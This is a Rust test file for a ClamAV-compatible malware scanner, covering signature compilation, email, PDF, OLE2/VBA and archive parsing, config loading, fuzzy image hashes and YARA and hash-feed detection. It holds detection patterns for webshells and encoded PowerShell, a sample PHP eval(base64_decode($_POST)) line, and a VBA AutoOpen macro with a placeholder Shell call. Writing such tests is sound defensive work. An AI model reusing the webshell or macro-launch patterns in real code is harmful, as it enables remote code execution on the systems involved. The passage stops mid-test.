use crate::cache::{CachedResult, ResultCache};
use crate::compile::compile;
use crate::config::load_config;
use crate::db::{swar_lower4, Db};
use crate::engine::{Limits, Scanner};
use crate::filetype::{self, Kind};
use crate::mime;
use crate::ole2;
use crate::pdf;
use flate2::write::{GzEncoder, ZlibEncoder};
use flate2::Compression;
use std::io::Write;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};

static TEST_SEQ: AtomicU64 = AtomicU64::new(0);

fn temp_dir(tag: &str) -> PathBuf {
    let n = TEST_SEQ.fetch_add(1, Ordering::Relaxed);
    let p = std::env::temp_dir().join(format!("scour-test-{}-{}-{tag}", std::process::id(), n));
    let _ = std::fs::remove_dir_all(&p);
    std::fs::create_dir_all(&p).unwrap();
    p
}

fn compile_sig_files(tag: &str, files: &[(&str, &str)]) -> (PathBuf, Db) {
    let dir = temp_dir(tag);
    let mut inputs = Vec::new();
    for (name, body) in files {
        let p = dir.join(name);
        std::fs::write(&p, body).unwrap();
        inputs.push(p);
    }
    let out = dir.join("test.scdb");
    compile(&inputs, &out).unwrap();
    let db = Db::open(&out).unwrap();
    (dir, db)
}

#[test]
fn test_swar_lower4_exhaustive() {
    for b in 0..=255u8 {
        let v = u32::from_le_bytes([b, b.wrapping_add(1), b.wrapping_add(37), 255 - b]);
        let got = swar_lower4(v).to_le_bytes();
        let exp = [
            b.to_ascii_lowercase(),
            b.wrapping_add(1).to_ascii_lowercase(),
            b.wrapping_add(37).to_ascii_lowercase(),
            (255 - b).to_ascii_lowercase(),
        ];
        assert_eq!(got, exp, "failed for byte {b:#x}");
    }
}

#[test]
fn test_ldb_triggers_counts_distinct_wide_fullword_pcre_and_2byte() {
    let hex = |s: &str| s.bytes().map(|b| format!("{b:02x}")).collect::<String>();
    let ldb = format!(
        "\
Test.And;Target:0;0&1&2;{};{};{}\n\
Test.ExactDistinct;Target:0;(0|1|2)=2,2;{};{};{}\n\
Test.CountGt;Target:0;0>2;{}\n\
Test.Negated;Target:0;0&(1=0);{};{}\n\
Test.Nocase;Target:0;0;{}::i\n\
Test.WideFullword;Target:0;0;{}::wf\n\
Test.Pcre;Target:0;1;{};0/evil_[0-9]{{3}}_payload/i\n\
Test.PcreOffset;Target:0;1;{};0:0/HEADER_[A-Z]+/\n\
Test.Short2Ldb;Target:0;0&1;7a79;{}\n\
",
        hex("ALPHA_SIG"),
        hex("BETA_SIG"),
        hex("GAMMA_SIG"),
        hex("D_ONE"),
        hex("D_TWO"),
        hex("D_THREE"),
        hex("REPEAT_ME"),
        hex("MUST_HAVE"),
        hex("FORBIDDEN"),
        hex("MixedCaseToken"),
        hex("cat"),
        hex("PCRE_TRIG"),
        hex("OFF_PCRE_TRIG"),
        hex("SHORT2_PARTNER"),
    );
    let ndb = "Test.Short2Ndb:0:*:f1e2??f3\nTest.FixedZero:0:0:4d414749435f5a45524f\n";
    let (dir, db) = compile_sig_files("engine", &[("a.ldb", &ldb), ("a.ndb", ndb)]);
    let lim = Limits::default();

    // AND conjunction
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx ALPHA_SIG yy BETA_SIG zz"), None);
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx ALPHA_SIG yy BETA_SIG zz GAMMA_SIG"), Some("Test.And".into()));

    // Exact =2,2 distinct count semantics: 2 matches of D_ONE only (1 distinct) must NOT match!
    assert_eq!(Scanner::new(&db, &lim).scan(b"D_ONE ... D_ONE"), None);
    // 1 match of D_ONE + 1 match of D_TWO (2 total, 2 distinct) MUST match!
    assert_eq!(Scanner::new(&db, &lim).scan(b"D_ONE ... D_TWO"), Some("Test.ExactDistinct".into()));
    // 3 matches (2x D_ONE + 1x D_TWO) must NOT match =2,2!
    assert_eq!(Scanner::new(&db, &lim).scan(b"D_ONE D_ONE D_TWO"), None);

    // Count > 2
    assert_eq!(Scanner::new(&db, &lim).scan(b"REPEAT_ME REPEAT_ME"), None);
    assert_eq!(Scanner::new(&db, &lim).scan(b"REPEAT_ME REPEAT_ME REPEAT_ME"), Some("Test.CountGt".into()));

    // Negated subsignature
    assert_eq!(Scanner::new(&db, &lim).scan(b"MUST_HAVE and FORBIDDEN"), None);
    assert_eq!(Scanner::new(&db, &lim).scan(b"MUST_HAVE alone"), Some("Test.Negated".into()));

    // Nocase (folded into exact 4-byte Bloom table!)
    assert_eq!(Scanner::new(&db, &lim).scan(b"mIxEdCaSeToKeN"), Some("Test.Nocase".into()));

    // Wide fullword boundary check: UTF-16LE "acat" must NOT match `cat::wf`, whereas " cat " MUST!
    let utf16 = |s: &str| s.bytes().flat_map(|b| [b, 0u8]).collect::<Vec<u8>>();
    assert_eq!(Scanner::new(&db, &lim).scan(&utf16("acat")), None);
    assert_eq!(Scanner::new(&db, &lim).scan(&utf16("cats")), None);
    assert_eq!(Scanner::new(&db, &lim).scan(&utf16(" cat ")), Some("Test.WideFullword".into()));

    // PCRE subsignature
    assert_eq!(Scanner::new(&db, &lim).scan(b"PCRE_TRIG no match"), None);
    assert_eq!(Scanner::new(&db, &lim).scan(b"PCRE_TRIG ... EVIL_123_PAYLOAD"), Some("Test.Pcre".into()));
    assert_eq!(Scanner::new(&db, &lim).scan(b"HEADER_OK ... OFF_PCRE_TRIG"), Some("Test.PcreOffset".into()));

    // 2-byte anchor NDB and LDB
    assert_eq!(Scanner::new(&db, &lim).scan(b"\x00\xf1\xe2\x99\xf3\x00"), Some("Test.Short2Ndb".into()));
    assert_eq!(Scanner::new(&db, &lim).scan(b"zy ... SHORT2_PARTNER"), Some("Test.Short2Ldb".into()));

    // Fixed offset 0 trigger
    assert_eq!(Scanner::new(&db, &lim).scan(b"XMAGIC_ZERO"), None);
    assert_eq!(Scanner::new(&db, &lim).scan(b"MAGIC_ZERO trailing"), Some("Test.FixedZero".into()));

    // Self-overlapping repeated bytes (regression test for NetWiredRC-1 `MMMMMM` in non-trigger subsig)
    let ov_ldb = format!("Test.Overlap;Target:0;0&1;{};{}\n", hex("UNIQUE_TRIGGER_OV"), hex("MMMMMM"));
    let (ov_dir, ov_db) = compile_sig_files("overlap", &[("ov.ldb", &ov_ldb)]);
    assert_eq!(Scanner::new(&ov_db, &lim).scan(b"UNIQUE_TRIGGER_OV xx MMMMMM yy"), Some("Test.Overlap".into()));
    let _ = std::fs::remove_dir_all(&ov_dir);

    // ALLMATCHSCAN returns multiple matches
    let all = Scanner::new(&db, &lim).scan_all(b"MAGIC_ZERO MUST_HAVE mIxEdCaSeToKeN");
    assert!(all.contains(&"Test.FixedZero".to_string()));
    assert!(all.contains(&"Test.Negated".to_string()));
    assert!(all.contains(&"Test.Nocase".to_string()));

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_mime_email_extraction_and_container() {
    let hex = |s: &str| s.bytes().map(|b| format!("{b:02x}")).collect::<String>();
    let ldb = format!("Test.MailPayload;Target:0,Container:CL_TYPE_MAIL;0;{}\n", hex("SECRET_MAIL_MALWARE"));
    let (dir, db) = compile_sig_files("mime", &[("m.ldb", &ldb)]);
    let lim = Limits::default();

    // Base64("SECRET_MAIL_MALWARE") = "U0VDUkVUX01BSUxfTUFMV0FSRQ=="
    let eml = concat!(
        "From: attacker@example.com\r\n",
        "To: victim@example.com\r\n",
        "MIME-Version: 1.0\r\n",
        "Content-Type: multipart/mixed; boundary=\"BOUND123\"\r\n\r\n",
        "--BOUND123\r\n",
        "Content-Type: text/plain\r\n\r\n",
        "Hello!\r\n",
        "--BOUND123\r\n",
        "Content-Type: application/octet-stream\r\n",
        "Content-Transfer-Encoding: base64\r\n\r\n",
        "U0VDUkVUX01B\r\nSUxfTUFMV0FSRQ==\r\n",
        "--BOUND123--\r\n"
    );
    assert_eq!(filetype::detect(eml.as_bytes()), Kind::Mail);
    assert_eq!(Scanner::new(&db, &lim).scan(eml.as_bytes()), Some("Test.MailPayload".into()));
    // Without mail container, CL_TYPE_MAIL rule must NOT fire
    assert_eq!(Scanner::new(&db, &lim).scan(b"SECRET_MAIL_MALWARE"), None);

    // Quoted-printable decoding unit check
    assert_eq!(mime::decode_quoted_printable(b"hello=20=\r\nworld=21", 1024), b"hello world!");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn mail_report_attributes_repeated_hits_to_each_attachment() {
    let (dir, db) = compile_sig_files("attachment-findings", &[("test.ndb", "Test.Attached:0:*:6D61726B65722D70617274\n")]);
    let mail = concat!(
        "From: sender@example.test\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=A\r\n\r\n",
        "--A\r\nContent-Type: text/plain\r\n\r\nmarker-part\r\n",
        "--A\r\nContent-Disposition: attachment; filename=\"same.bin\"\r\nContent-Transfer-Encoding: base64\r\n\r\nbWFya2VyLXBhcnQ=\r\n",
        "--A\r\nContent-Disposition: attachment; filename=\"clean.bin\"\r\n\r\nclean\r\n",
        "--A\r\nContent-Type: multipart/mixed; boundary=B\r\n\r\n",
        "--B\r\nContent-Disposition: attachment; filename*=utf-8''same%2Ebin\r\nContent-Transfer-Encoding: base64\r\n\r\nbWFya2VyLXBhcnQ=\r\n",
        "--B\r\nContent-Disposition: attachment\r\nContent-Transfer-Encoding: base64\r\n\r\nbWFya2VyLXBhcnQ=\r\n",
        "--B--\r\n--A--\r\n"
    );
    let limits = Limits::default();
    let (report, found) = Scanner::new(&db, &limits).scan_email_report(mail.as_bytes());
    assert_eq!(report.matches, ["Test.Attached"]);
    assert_eq!(found.iter().map(|f| (f.part.as_str(), f.filename.as_deref())).collect::<Vec<_>>(),
               [("2", Some("same.bin")), ("4.1", Some("same.bin")), ("4.2", None)]);
    assert!(found.iter().all(|f| f.matches == ["Test.Attached"]));
    let body = b"From: sender@example.test\r\nMIME-Version: 1.0\r\nContent-Type: text/plain\r\n\r\nmarker-part";
    let (report, found) = Scanner::new(&db, &limits).scan_email_report(body);
    assert!(!report.matches.is_empty() && found.is_empty());
    let _ = std::fs::remove_dir_all(dir);
}

#[test]
fn test_pdf_filters_and_container() {
    let hex = |s: &str| s.bytes().map(|b| format!("{b:02x}")).collect::<String>();
    let ldb = format!("Test.PdfPayload;Target:0,Container:CL_TYPE_PDF;0;{}\n", hex("HIDDEN_PDF_EXPLOIT"));
    let (dir, db) = compile_sig_files("pdf", &[("p.ldb", &ldb)]);
    let lim = Limits::default();

    let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
    enc.write_all(b"BT /F1 12 Tf (HIDDEN_PDF_EXPLOIT) Tj ET").unwrap();
    let compressed = enc.finish().unwrap();

    let mut pdf_bytes = Vec::new();
    pdf_bytes.extend_from_slice(b"%PDF-1.7\n1 0 obj\n<< /Length 99 /Filter /FlateDecode >>\nstream\n");
    pdf_bytes.extend_from_slice(&compressed);
    pdf_bytes.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");

    assert_eq!(filetype::detect(&pdf_bytes), Kind::Pdf);
    assert_eq!(Scanner::new(&db, &lim).scan(&pdf_bytes), Some("Test.PdfPayload".into()));

    // Test ASCIIHex and ASCII85 decoders
    assert_eq!(pdf::decode_ascii_hex(b"48 65 6C 6C 6F>", 1024), b"Hello");
    assert_eq!(pdf::decode_ascii85(b"87cURD]j7BEbo80~>", 1024).unwrap(), b"Hello world!");
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_ole2_and_vba_decompression_and_cycle_safety() {
    // 1. Test MS-OVBA RLE decompression with literal + backreference CopyToken
    // Construct compressed chunk for "Attribute VB_Name = \"AAAAABBBBB\""
    // Signature 0x01, uncompressed chunk (compressed_flag = 0) of "Attribute VB_Name = \"Evil\"\nShell \"calc.exe\""
    let vba_plain = b"Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\nShell \"EVIL_VBA_PAYLOAD\"\r\nEnd Sub\r\n";
    let mut vba_comp = Vec::new();
    vba_comp.push(0x01);
    let hdr: u16 = 0x3000 | ((vba_plain.len() as u16) - 1); // sig=0b011, compressed=0
    vba_comp.extend_from_slice(&hdr.to_le_bytes());
    vba_comp.extend_from_slice(vba_plain);
    assert_eq!(ole2::decompress_vba(&vba_comp, 4096).unwrap(), vba_plain);

    // Compressed chunk with CopyToken: "AAAA" (literal 'A' + copy offset=1 len=3)
    let mut rle = vec![0x01];
    let payload: [u8; 4] = [0b0000_0010, b'A', 0x00, 0x00]; // flags: bit0=lit 'A', bit1=copy(off=1, len=3)
    let chdr: u16 = 0xB000 | ((payload.len() as u16) - 1); // sig=0b011, compressed=1
    rle.extend_from_slice(&chdr.to_le_bytes());
    rle.extend_from_slice(&payload);
    assert_eq!(ole2::decompress_vba(&rle, 4096).unwrap(), b"AAAA");

    // 2. Build a real minimal 512-byte-sector OLE2 file containing a VBA stream + test Target 2 & CL_TYPE_MSOLE2!
    let mut ole = vec![0u8; 512 * 4]; // header + sect 0 (FAT) + sect 1 (Dir) + sect 2 (Module1 stream)
    ole[0..8].copy_from_slice(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
    ole[30..32].copy_from_slice(&9u16.to_le_bytes()); // sector_shift = 9 (512B)
    ole[32..34].copy_from_slice(&6u16.to_le_bytes()); // mini_shift = 6 (64B)
    ole[48..52].copy_from_slice(&1u32.to_le_bytes()); // dir_first = sector 1
    ole[56..60].copy_from_slice(&0u32.to_le_bytes()); // mini_cutoff = 0 (use regular FAT for all streams)
    ole[60..64].copy_from_slice(&0xFFFF_FFFEu32.to_le_bytes()); // minifat = ENDOFCHAIN
    ole[68..72].copy_from_slice(&0xFFFF_FFFEu32.to_le_bytes()); // difat = ENDOFCHAIN
    // DIFAT[0] = sector 0 (FAT)
    ole[76..80].copy_from_slice(&0u32.to_le_bytes());
    for i in 1..109 {
        ole[76 + i * 4..80 + i * 4].copy_from_slice(&0xFFFF_FFFFu32.to_le_bytes());
    }
    // Sector 0 (offset 512): FAT
    ole[512..516].copy_from_slice(&0xFFFF_FFFDu32.to_le_bytes()); // sect 0 = FATSECT
    ole[516..520].copy_from_slice(&0xFFFF_FFFEu32.to_le_bytes()); // sect 1 = ENDOFCHAIN (Dir)
    ole[520..524].copy_from_slice(&0xFFFF_FFFEu32.to_le_bytes()); // sect 2 = ENDOFCHAIN (Stream)
    // Sector 1 (offset 1024): Directory (Entry 0 = Root, Entry 1 = Module1)
    let root_name: Vec<u8> = "Root Entry\0".encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    ole[1024..1024 + root_name.len()].copy_from_slice(&root_name);
    ole[1024 + 64..1024 + 66].copy_from_slice(&(root_name.len() as u16).to_le_bytes());
    ole[1024 + 66] = 5; // Root Storage
    ole[1024 + 116..1024 + 120].copy_from_slice(&0xFFFF_FFFEu32.to_le_bytes());

    let e1 = 1024 + 128;
    let mname: Vec<u8> = "Module1\0".encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
    ole[e1..e1 + mname.len()].copy_from_slice(&mname);
    ole[e1 + 64..e1 + 66].copy_from_slice(&(mname.len() as u16).to_le_bytes());
    ole[e1 + 66] = 2; // Stream
    ole[e1 + 116..e1 + 120].copy_from_slice(&2u32.to_le_bytes()); // start = sector 2
    // Put compressed VBA with compressed flag = 1 starting with "Attribute VB_Name..."
    let mut mod_stream = Vec::new();
    mod_stream.extend_from_slice(&[0u8; 8]); // fake performance cache prefix
    mod_stream.push(0x01);
    // Build a valid compressed chunk containing literal flags (all 0 flag bytes) for vba_plain
    let mut cbody = Vec::new();
    for chunk8 in vba_plain.chunks(8) {
        cbody.push(0x00); // all 8 literals
        cbody.extend_from_slice(chunk8);
    }
    let chdr: u16 = 0xB000 | ((cbody.len() as u16) - 1);
    mod_stream.extend_from_slice(&chdr.to_le_bytes());
    mod_stream.extend_from_slice(&cbody);
    ole[e1 + 120..e1 + 124].copy_from_slice(&(mod_stream.len() as u32).to_le_bytes());
    ole[1536..1536 + mod_stream.len()].copy_from_slice(&mod_stream);

    let hex = |s: &str| s.bytes().map(|b| format!("{b:02x}")).collect::<String>();
    let ldb = format!("Test.Ole2Vba;Target:2,Container:CL_TYPE_MSOLE2;0;{}\n", hex("EVIL_VBA_PAYLOAD"));
    let (dir, db) = compile_sig_files("ole2", &[("o.ldb", &ldb)]);
    assert_eq!(filetype::detect(&ole), Kind::Ole2);
    assert_eq!(Scanner::new(&db, &Limits::default()).scan(&ole), Some("Test.Ole2Vba".into()));

    // 3. Adversarial FAT cycle: sector 2 points to itself -> must terminate immediately without hanging!
    ole[520..524].copy_from_slice(&2u32.to_le_bytes());
    let _ = ole2::extract_streams(&ole, 1 << 20, 1 << 20);
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_archives_and_heuristics_and_malformed_inputs() {
    let hex = |s: &str| s.bytes().map(|b| format!("{b:02x}")).collect::<String>();
    let ndb = format!("Test.Payload:0:*:{}\n", hex("MALWARE_INSIDE_ARCHIVE"));
    let (dir, db) = compile_sig_files("arch", &[("a.ndb", &ndb)]);
    let lim = Limits::default();

    // Gzip
    let mut gz = GzEncoder::new(Vec::new(), Compression::fast());
    gz.write_all(b"hello MALWARE_INSIDE_ARCHIVE world").unwrap();
    let gz_bytes = gz.finish().unwrap();
    assert_eq!(Scanner::new(&db, &lim).scan(&gz_bytes), Some("Test.Payload".into()));

    // Heuristic MaxFileSize alert
    let hlim = Limits {
        max_file_size: 10,
        alert_exceeds_max: true,
        ..Limits::default()
    };
    assert_eq!(
        Scanner::new(&db, &hlim).scan(b"0123456789abcdef"),
        Some("Heuristics.Limits.Exceeded.MaxFileSize".into())
    );

    // Malformed TAR with huge octal size must not overflow/panic
    let mut bad_tar = vec![0u8; 1024];
    bad_tar[257..262].copy_from_slice(b"ustar");
    bad_tar[124..135].copy_from_slice(b"77777777777");
    bad_tar[156] = b'0';
    assert_eq!(Scanner::new(&db, &lim).scan(&bad_tar), None);

    // Corrupt .scdb must return clean Err without panicking
    let corrupt_path = dir.join("corrupt.scdb");
    std::fs::write(&corrupt_path, b"SCDB\x0b\0\0\0\xFF\xFF\xFF\xFF\0\0\0\0").unwrap();
    assert!(Db::open(&corrupt_path).is_err());

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn normalized_html_and_text_keep_their_targets() {
    let rules = "Bench.Entity:3:*:61266263\nBench.Spaces:7:*:61206263\n";
    let (dir, db) = compile_sig_files("norm-targets", &[("mixed.ndb", rules)]);
    // HTML: entities decoded in the normalised buffer (Target 3), no text (Target 7) scan
    let hits = Scanner::new(&db, &Limits::default()).scan_all(b"<html>A&amp;BC A  BC</html>");
    assert!(hits.iter().any(|v| v == "Bench.Entity"));
    assert!(!hits.iter().any(|v| v == "Bench.Spaces"));
    // text: whitespace runs collapsed in the normalised buffer (Target 7)
    let hits = Scanner::new(&db, &Limits::default()).scan_all(b"plain text A  BC\n");
    assert!(hits.iter().any(|v| v == "Bench.Spaces"));
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn spill_reservation_lives_until_upload_is_dropped() {
    use crate::server::{SpillBudget, UploadWriter};
    let dir = temp_dir("spill-budget");
    let len = (4 << 20) + 1024;
    let budget = SpillBudget::new(len);
    let mut first = UploadWriter::new(&dir, &budget, Some(len)).unwrap();
    assert!(UploadWriter::new(&dir, &budget, Some(len)).is_err());
    first.append(&vec![5; len as usize]).unwrap();
    let body = first.finish().unwrap();
    assert_eq!(body.data.as_slice().len(), len as usize);
    assert!(UploadWriter::new(&dir, &budget, Some(len)).is_err());
    drop(body);
    let mut chunked = UploadWriter::new(&dir, &budget, None).unwrap();
    chunked.append(&vec![0; len as usize]).unwrap();
    assert!(chunked.append(&[0]).is_err());
    drop(chunked);
    assert!(UploadWriter::new(&dir, &budget, Some(len)).is_ok());
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn test_cache_and_config() {
    use crate::engine::{ScanReport, ScanSignals};
    let cache = ResultCache::new(64);
    let h = ResultCache::hash_data(b"hello world");
    let clean_rep = ScanReport { matches: Vec::new(), detected_type: "text", entropy: 2.8, signals: ScanSignals::default(), urls: None, similarity: None, phishing: Vec::new(), heuristics: None, ml: None, assessment: None, prompt_shield: None };
    assert!(cache.get(1, false, 11, h).is_none());
    cache.insert(1, false, 11, h, CachedResult::Report(clean_rep));
    assert!(matches!(cache.get(1, false, 11, h), Some(CachedResult::Report(ref r)) if r.matches.is_empty()));
    // Different db_gen or allmatch must miss
    assert!(cache.get(2, false, 11, h).is_none());
    assert!(cache.get(1, true, 11, h).is_none());
    cache.clear();
    assert!(cache.get(1, false, 11, h).is_none());

    let dir = temp_dir("cfg");
    let cp = dir.join("scour.toml");
    std::fs::write(
        &cp,
        "[server]\ndb = \"/tmp/a.scdb\"\nhttp = \"127.0.0.1:8080\"\nhttp_socket = \"/tmp/scour.sock\"\nsocket_mode = \"0660\"\napi_key = \"secret123\" # inline comment\nthreads = 6\ncache_size = 1024\n\n[clamd_compat]\nsocket = \"/tmp/clamd.sock\"\n\n[alerts]\nencrypted = true\nmacros = true\n",
    )
    .unwrap();
    let cfg = load_config(&cp).unwrap();
    assert_eq!(cfg.threads, Some(6));
    assert_eq!(cfg.socket_mode, Some(0o660));
    assert_eq!(cfg.http_addr.as_deref(), Some("127.0.0.1:8080"));
    assert_eq!(cfg.http_socket.as_deref(), Some(std::path::Path::new("/tmp/scour.sock")));
    assert_eq!(cfg.clamd_socket.as_deref(), Some(std::path::Path::new("/tmp/clamd.sock")));
    assert_eq!(cfg.http_api_key.as_deref(), Some("secret123"));
    assert_eq!(cfg.cache_size, Some(1024));
    assert!(cfg.limits.alert_encrypted);
    assert!(cfg.limits.alert_macros);

    // MIME mismatch checks
    assert!(crate::http::is_mime_mismatch("image/png", "pe"));
    assert!(crate::http::is_mime_mismatch("image/jpeg", "html"));
    assert!(!crate::http::is_mime_mismatch("image/png", "png"));
    assert!(!crate::http::is_mime_mismatch("application/octet-stream", "pe"));
    assert!(!crate::http::is_mime_mismatch("application/vnd.openxmlformats-officedocument.wordprocessingml.document", "zip"));
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_fuzzy_img_parity_and_ldb() {
    use image::{ImageFormat, Rgb, RgbImage};
    let make_png = |f: &dyn Fn(u32, u32) -> [u8; 3]| -> Vec<u8> {
        let mut im = RgbImage::new(64, 64);
        for y in 0..64 {
            for x in 0..64 {
                im.put_pixel(x, y, Rgb(f(x, y)));
            }
        }
        let mut buf = std::io::Cursor::new(Vec::new());
        im.write_to(&mut buf, ImageFormat::Png).unwrap();
        buf.into_inner()
    };

    // Exact bit-for-bit parity with `sigtool --fuzzy-img` (ClamAV 1.5.4)
    let checker = make_png(&|x, y| if ((x / 8) + (y / 8)) % 2 == 0 { [255; 3] } else { [0; 3] });
    let quad = make_png(&|x, y| {
        if x < 32 && y < 32 { [255, 0, 0] }
        else if x >= 32 && y < 32 { [0, 255, 0] }
        else if x < 32 { [0, 0, 255] }
        else { [255, 255, 255] }
    });
    assert_eq!(crate::img::fuzzy_image_hash(&checker), Some(0x8055_0055_0055_0055));
    assert_eq!(crate::img::fuzzy_image_hash(&quad), Some(0xb34c_b2b3_494c_b2b3));

    // Also verify real system PNGs if present on host
    for (path, expected) in [
        ("/usr/share/pixmaps/debian-logo.png", 0xc495_4f5a_1c69_7939u64),
        ("/usr/share/pixmaps/htop.png", 0xc2b6_27b2_c8e3_3f18u64),
    ] {
        if let Ok(b) = std::fs::read(path) {
            assert_eq!(crate::img::fuzzy_image_hash(&b), Some(expected), "mismatch on {path}");
        }
    }

    // Corrupt / truncated images must cleanly return None
    assert_eq!(crate::img::fuzzy_image_hash(b"\x89PNG\r\n\x1a\ncorrupt"), None);
    assert_eq!(crate::img::fuzzy_image_hash(b""), None);

    // End-to-end LDB detection on raw PNG AND embedded HTML data:image/png;base64,...
    let sigs = "Test.Phish.Logo;Engine:150-255,Target:5;0;fuzzy_img#b34cb2b3494cb2b3#0\n";
    let (dir, db) = compile_sig_files("fuzzy", &[("f.ldb", sigs)]);
    let lim = Limits::default();
    assert_eq!(Scanner::new(&db, &lim).scan(&quad), Some("Test.Phish.Logo".into()));
    assert_eq!(Scanner::new(&db, &lim).scan(&checker), None);

    // Embed the quad PNG as base64 inside an HTML page
    const B64: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut b64 = String::new();
    for chunk in quad.chunks(3) {
        let n = ((chunk[0] as u32) << 16)
            | ((*chunk.get(1).unwrap_or(&0) as u32) << 8)
            | (*chunk.get(2).unwrap_or(&0) as u32);
        b64.push(B64[((n >> 18) & 63) as usize] as char);
        b64.push(B64[((n >> 12) & 63) as usize] as char);
        b64.push(if chunk.len() > 1 { B64[((n >> 6) & 63) as usize] as char } else { '=' });
        b64.push(if chunk.len() > 2 { B64[(n & 63) as usize] as char } else { '=' });
    }
    let html = format!("<html><body><img src=\"data:image/png;base64,{b64}\"></body></html>");
    assert_eq!(Scanner::new(&db, &lim).scan(html.as_bytes()), Some("Test.Phish.Logo".into()));
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_v6_parity_features() {
    let ldb = concat!(
        // 1. Fancy-regex backreference + named backreference (?P=name)
        "Test.FancyBackref;Target:0;0&1;46414e43595f;0/FANCY_(?<tok>[a-z]{4})_(?P=tok)/i\n",
        // 2. Fancy-regex negative lookbehind
        "Test.FancyLookbehind;Target:0;0&1;696e6a656374;0/(?<!\\w)inject\\d+\\.js/\n",
        // 3. Multi-byte negated alternative !(536574) ("Set")
        "Test.NegMultiAlt;Target:0;0;41424344!(536574)45464748\n",
        // 4. ByteCmp: 2-byte big-endian unsigned > 512 at offset +4 from subsig 0
        "Test.ByteCmp;Target:0;0&1;42434d50;0(>>4#ib2#>512)\n",
        // 5. Semicolon inside PCRE + spaces in expression
        "Test.SemiPcre;Target:0;0 & 1;53454d49;0/SEMI;BAR/i\n",
        // 6. HandlerType:CL_TYPE_HTML
        "Test.HandlerHtml;Target:0,HandlerType:CL_TYPE_HTML;0;68616e646c65725f68746d6c\n",
    );
    let (dir, db) = compile_sig_files("v6feat", &[("v6.ldb", ldb)]);
    let lim = Limits::default();

    // Fancy backreference
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx FANCY_abcd_ABCD yy"), Some("Test.FancyBackref".into()));
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx FANCY_abcd_efgh yy"), None);

    // Fancy lookbehind
    assert_eq!(Scanner::new(&db, &lim).scan(b"run inject42.js now"), Some("Test.FancyLookbehind".into()));
    assert_eq!(Scanner::new(&db, &lim).scan(b"run myinject42.js now"), None);

    // Multi-byte negated alternative
    assert_eq!(Scanner::new(&db, &lim).scan(b"ABCDXyzEFGH"), Some("Test.NegMultiAlt".into()));
    assert_eq!(Scanner::new(&db, &lim).scan(b"ABCDSetEFGH"), None);

    // ByteCmp: big-endian u16 at +4 from "BCMP"
    assert_eq!(Scanner::new(&db, &lim).scan(b"BCMP\x02\x01"), Some("Test.ByteCmp".into())); // 513 > 512
    assert_eq!(Scanner::new(&db, &lim).scan(b"BCMP\x02\x00"), None); // 512 not > 512

    // Semicolon inside PCRE + spaces in expr
    assert_eq!(Scanner::new(&db, &lim).scan(b"prefix SEMI;bar suffix"), Some("Test.SemiPcre".into()));

    // HandlerType:CL_TYPE_HTML (HTML content is matched in its lowercased normalised buffers)
    assert_eq!(Scanner::new(&db, &lim).scan(b"<html><body>HANDLER_HTML</body></html>"), Some("Test.HandlerHtml".into()));
    assert_eq!(Scanner::new(&db, &lim).scan(b"plain text HANDLER_HTML"), None);

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_yara_and_hash_feeds() {
    let yar = r#"
rule Yara_WebShell_Demo {
    strings:
        $a = "eval(base64_decode(" ascii nocase
        $b = "powershell -enc" wide
        $h = { DE AD BE EF ?? 42 }
    condition:
        (any of ($a, $b) or $h) and filesize < 4KB
}
"#;
    let payload_hash_target = b"known-malware-sample-bytes-12345";
    let sha256_hex = {
        use sha2::{Digest, Sha256};
        let d = Sha256::digest(payload_hash_target);
        d.iter().map(|b| format!("{b:02x}")).collect::<String>()
    };
    let csv_feed = format!(
        "# MalwareBazaar-style CSV\n\"2026-01-01\",\"{sha256_hex}\",\"00000000000000000000000000000000\",\"0000000000000000000000000000000000000000\",\"rep\",\"dropper.exe\",\"exe\",\"application/x-dosexec\",\"AgentTesla\"\n"
    );
    let plain_target = b"plain-sha256-list-malware";
    let plain_hex = {
        use sha2::{Digest, Sha256};
        let d = Sha256::digest(plain_target);
        d.iter().map(|b| format!("{b:02x}")).collect::<String>()
    };
    let (dir, db) = compile_sig_files("yara_feed", &[("rules.yar", yar), ("bazaar.csv", &csv_feed), ("ioc.sha256", &format!("{plain_hex}\n"))]);
    let lim = Limits::default();

    // YARA ASCII nocase
    assert_eq!(Scanner::new(&db, &lim).scan(b"<?php EVAL(BASE64_DECODE($_POST[x])); ?>"), Some("Yara.Yara_WebShell_Demo".into()));
    // YARA wide
    let wide_ps: Vec<u8> = b"powershell -enc".iter().flat_map(|&b| [b, 0]).collect();
    assert_eq!(Scanner::new(&db, &lim).scan(&wide_ps), Some("Yara.Yara_WebShell_Demo".into()));
    // YARA hex wildcard
    assert_eq!(Scanner::new(&db, &lim).scan(b"xx\xDE\xAD\xBE\xEF\x99\x42yy"), Some("Yara.Yara_WebShell_Demo".into()));
    // YARA filesize < 4KB constraint respected
    let mut big = vec![b'A'; 5000];
    big[..20].copy_from_slice(b"eval(base64_decode(x");
    assert_eq!(Scanner::new(&db, &lim).scan(&big), None);

    // Threat-intel CSV SHA-256 feed + plain .sha256 feed
    let hit = Scanner::new(&db, &lim).scan(payload_hash_target);
    assert!(hit.as_deref().is_some_and(|s| s.contains("AgentTesla")), "got {hit:?}");
    let hit2 = Scanner::new(&db, &lim).scan(plain_target);
